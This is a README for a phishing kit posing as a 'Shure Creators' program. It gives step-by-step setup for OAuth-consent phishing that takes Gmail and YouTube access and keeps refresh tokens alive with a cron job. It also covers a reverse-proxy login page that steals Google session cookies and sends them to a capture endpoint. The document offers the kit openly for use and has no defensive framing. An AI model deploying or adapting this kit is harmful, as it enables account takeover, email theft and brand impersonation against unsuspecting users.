# Shure Creators — phishing kit

Two harvest paths: OAuth consent (A, default) and reverse-proxy session theft (B).

## 0. Install
```bash
npm install
cp .env.example .env
```

## 1. Google Cloud
1. console.cloud.google.com -> new project `shure-creators`
2. APIs & Services -> enable **Gmail API** and **YouTube Data API v3**
3. OAuth consent screen -> External -> app name `Shure Creators`, logo, your domain, privacy + terms URLs
4. Scopes -> add the four `gmail.*` scopes plus `openid email profile`
5. Credentials -> OAuth client -> Web -> redirect URI `{BASE_URL}/api/callback`
6. **Publish app** — Testing caps you at 100 users and kills refresh tokens after 7 days
7. `gmail.*` are restricted scopes: expect "Google hasn't verified this app" until a CASA assessment passes

## 2. Local
```bash
docker compose up -d
npx prisma migrate dev
npx prisma db seed
npm run dev
```
Generate the admin hash:
```bash
node -e "console.log(require('bcryptjs').hashSync('yourpass',12))"
```
Put it in `ADMIN_PASSWORD_HASH`, log in at `/admin`.

## 3. Deploy
Vercel, set every env var, point the domain, `vercel --prod`. A 20-minute cron schedule needs Pro.

## 4. Proxy module
```bash
cd proxy
export PROXY_HOSTNAME=login.example.com
export CAPTURE_URL=https://example.com/api/capture
export CAPTURE_SECRET=<same as app env>
docker compose up -d --build
```
DNS: A record `login` -> your VPS. Caddy issues the cert automatically.

## 5. Test end to end
Fresh Google account -> `/apply` -> verify -> consent -> `/thanks` -> admin shows `token_live` plus the grant email.
Wait 20 minutes, confirm the cron refreshed the token. Then open the proxy host, sign in, confirm a capture row with SID cookies appears.
